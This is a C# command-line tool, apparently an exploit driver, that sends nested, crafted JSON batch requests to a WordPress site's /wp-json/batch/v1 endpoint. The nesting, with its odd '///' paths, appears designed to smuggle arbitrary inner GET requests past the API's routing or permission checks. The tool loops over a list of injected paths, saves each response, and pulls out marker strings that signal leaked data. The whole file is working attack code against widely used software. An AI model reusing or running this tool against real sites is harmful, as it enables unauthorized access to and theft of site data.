using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net.Sockets;
using System.Text;

// Inject.exe <host> <port> <listFile> <outDir>
// listFile 每行: name<TAB>pathWithQuery   (pathWithQuery 需已 URL 编码，直接放进内层 GET)
class Inject
{
    static string Esc(string s)
    {
        StringBuilder sb = new StringBuilder();
        foreach (char c in s)
        {
            if (c == '"' || c == '\\') sb.Append('\\').Append(c);
            else if (c < 0x20) sb.Append("\\u").Append(((int)c).ToString("x4"));
            else sb.Append(c);
        }
        return sb.ToString();
    }

    static string Payload(string pathWithQuery)
    {
        string inner = "{\"requests\":[{\"method\":\"POST\",\"path\":\"///\"},"
            + "{\"method\":\"GET\",\"path\":\"" + Esc(pathWithQuery) + "\"},"
            + "{\"method\":\"GET\",\"path\":\"/wp/v2/posts\"}]}";
        return "{\"requests\":[{\"method\":\"POST\",\"path\":\"///\"},"
            + "{\"method\":\"POST\",\"path\":\"/wp/v2/posts\",\"body\":" + inner + "},"
            + "{\"method\":\"POST\",\"path\":\"/batch/v1\",\"body\":{\"requests\":[]}}]}";
    }

    static byte[] Send(string host, int port, string path, string body)
    {
        using (TcpClient c = new TcpClient())
        {
            c.Connect(host, port);
            c.ReceiveTimeout = 120000;
            NetworkStream ns = c.GetStream();
            byte[] bb = Encoding.UTF8.GetBytes(body);
            string head = "POST " + path + " HTTP/1.1\r\nHost: " + host + ":" + port
                + "\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/json\r\nContent-Length: " + bb.Length
                + "\r\nConnection: close\r\n\r\n";
            byte[] hb = Encoding.ASCII.GetBytes(head);
            ns.Write(hb, 0, hb.Length);
            ns.Write(bb, 0, bb.Length);
            ns.Flush();
            MemoryStream ms = new MemoryStream();
            byte[] buf = new byte[16384];
            int n;
            try { while ((n = ns.Read(buf, 0, buf.Length)) > 0) ms.Write(buf, 0, n); } catch { }
            return ms.ToArray();
        }
    }

    static void Main(string[] args)
    {
        string host = args[0];
        int port = int.Parse(args[1]);
        string listFile = args[2];
        string outDir = args[3];
        Directory.CreateDirectory(outDir);
        foreach (string raw in File.ReadAllLines(listFile))
        {
            if (raw.Trim().Length == 0 || raw.TrimStart().StartsWith("#")) continue;
            string[] parts = raw.Split('\t');
            string name = parts[0];
            string pq = parts.Length > 1 ? parts[1] : "";
            string body = Payload(pq);
            Stopwatch sw = Stopwatch.StartNew();
            byte[] resp = Send(host, port, "/wp-json/batch/v1", body);
            sw.Stop();
            File.WriteAllBytes(Path.Combine(outDir, name + ".bin"), resp);
            string text = Encoding.UTF8.GetString(resp);
            Console.WriteLine("== " + name + "\t" + sw.ElapsedMilliseconds + "ms\t" + resp.Length + "B");
            int mi = text.IndexOf("||");
            if (mi >= 0)
            {
                int st = Math.Max(0, mi - 150);
                Console.WriteLine("   MARKER: " + text.Substring(st, Math.Min(400, text.Length - st)).Replace("\n", " "));
            }
            else
            {
                int ei = text.IndexOf("\"code\":\"rest_");
                int p2 = text.IndexOf("\"params\"");
                int pick = p2 >= 0 ? p2 : ei;
                Console.WriteLine("   " + (pick >= 0 ? text.Substring(pick, Math.Min(280, text.Length - pick)) : "no-code").Replace("\n", " "));
            }
            System.Threading.Thread.Sleep(700);
        }
    }
}
